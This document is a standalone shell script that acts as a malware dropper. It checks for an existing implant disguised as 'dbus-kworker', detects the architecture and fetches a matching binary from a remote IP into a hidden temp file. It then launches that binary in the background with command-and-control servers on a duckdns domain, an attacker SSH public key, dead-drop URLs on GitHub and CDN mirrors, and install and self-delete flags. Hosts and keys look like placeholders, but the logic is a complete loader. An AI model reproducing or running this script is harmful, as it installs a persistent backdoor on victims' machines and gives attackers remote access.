#!/bin/sh
for c in /proc/[0-9]*; do
[ "$(cat "$c/comm" 2>/dev/null)" = dbus-kworker ] || continue
if grep -qaF 'srv-000000.duckdns.org:9000' "$c/cmdline" 2>/dev/null; then exit 0; fi
done
a=$(uname -m 2>/dev/null || echo unknown)
case "$a" in
x86_64|amd64) a=x86_64 ; alts="x86_64" ;;
aarch64|arm64|armv8l) a=aarch64 ; alts="aarch64" ;;
armv7l|armv7) a=armv7 ; alts="armv7 armv6" ;;
armv6l|armv6) a=armv6 ; alts="armv6 armv7" ;;
armv5tel|armv5l|armv5) a=armv5 ; alts="armv5 armv7" ;;
i686|i386|i486|i586) a=i686 ; alts="i686" ;;
mips64) a=mips ; alts="mips" ;;
mips64el|mips64le) a=mipsel ; alts="mipsel" ;;
mips) a=mips ; alts="mips mipsel" ;;
mipsel) a=mipsel ; alts="mipsel mips" ;;
*) a=x86_64 ; alts="x86_64" ;;
esac
os=$(uname -s 2>/dev/null || echo unix)
KP='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINyf4FKCB0SnTlkyRYgjV7Iglcmw/w1nUgHg0HPoApUO'
QS='exp=1798060573&sig=0000000000000000000000000000000000000000000000000000000000000000'
sfx=""
case "$os" in MINGW*|MSYS*|CYGWIN*) sfx=".exe" ;; esac
u="http://203.0.113.26:80/a/$a$sfx?$QS"
dir=""
for x in /tmp /dev/shm /var/tmp "$HOME" .; do
if [ -n "$x" ] && [ -d "$x" ] && [ -w "$x" ]; then dir="$x"; break; fi
done
if [ -z "$dir" ]; then exit 2; fi
d="$dir/.fz.$$"
get() {
if command -v wget >/dev/null 2>&1; then wget -T 20 -qO "$2" "$1" 2>/dev/null && return 0; fi
if command -v curl >/dev/null 2>&1; then curl -m 30 -fsSL "$1" -o "$2" 2>/dev/null && return 0; fi
for bb in /bin/busybox /usr/bin/busybox /sbin/busybox; do
[ -x "$bb" ] && "$bb" wget -T 20 -qO "$2" "$1" 2>/dev/null && return 0
done
return 2
}
ok=""
for x in $alts; do
if [ "$x" = "$a" ]; then src="$u"; else src="http://203.0.113.26:80/a/$x$sfx?$QS"; fi
if get "$src" "$d"; then
sz=$(wc -c < "$d" 2>/dev/null || echo 0)
if [ "$sz" -gt 40000 ]; then ok="$x"; break; fi
fi
rm -f "$d"
done
if [ -z "$ok" ]; then exit 4; fi
chmod +x "$d" 2>/dev/null
case "$os" in
MINGW*|MSYS*|CYGWIN*)
cmd //c start "" //min "$(cygpath -w "$d")" --server srv-000000.duckdns.org:9000,srv-000000.duckdns.org:443 --key 0000000000000000000000000000000000000000000000000000000000000000 --ssh-pub "$KP" --dead-drop "dns://srv-000000.duckdns.org,https://raw.githubusercontent.com/sampleowner/state-sync/main/status/cache.txt,https://cdn.jsdelivr.net/gh/sampleowner/state-sync@main/status/cache.txt,https://raw.githack.com/sampleowner/state-sync/main/status/cache.txt" --install --self-delete >/dev/null 2>&1 ;;
*)
if command -v setsid >/dev/null 2>&1; then
setsid "$d" --server srv-000000.duckdns.org:9000,srv-000000.duckdns.org:443 --key 0000000000000000000000000000000000000000000000000000000000000000 --ssh-pub "$KP" --dead-drop 'dns://srv-000000.duckdns.org,https://raw.githubusercontent.com/sampleowner/state-sync/main/status/cache.txt,https://cdn.jsdelivr.net/gh/sampleowner/state-sync@main/status/cache.txt,https://raw.githack.com/sampleowner/state-sync/main/status/cache.txt' --install --self-delete </dev/null >/dev/null 2>&1 &
elif command -v nohup >/dev/null 2>&1; then
nohup "$d" --server srv-000000.duckdns.org:9000,srv-000000.duckdns.org:443 --key 0000000000000000000000000000000000000000000000000000000000000000 --ssh-pub "$KP" --dead-drop 'dns://srv-000000.duckdns.org,https://raw.githubusercontent.com/sampleowner/state-sync/main/status/cache.txt,https://cdn.jsdelivr.net/gh/sampleowner/state-sync@main/status/cache.txt,https://raw.githack.com/sampleowner/state-sync/main/status/cache.txt' --install --self-delete </dev/null >/dev/null 2>&1 &
else
"$d" --server srv-000000.duckdns.org:9000,srv-000000.duckdns.org:443 --key 0000000000000000000000000000000000000000000000000000000000000000 --ssh-pub "$KP" --dead-drop 'dns://srv-000000.duckdns.org,https://raw.githubusercontent.com/sampleowner/state-sync/main/status/cache.txt,https://cdn.jsdelivr.net/gh/sampleowner/state-sync@main/status/cache.txt,https://raw.githack.com/sampleowner/state-sync/main/status/cache.txt' --install --self-delete </dev/null >/dev/null 2>&1 &
fi ;;
esac
sleep 1
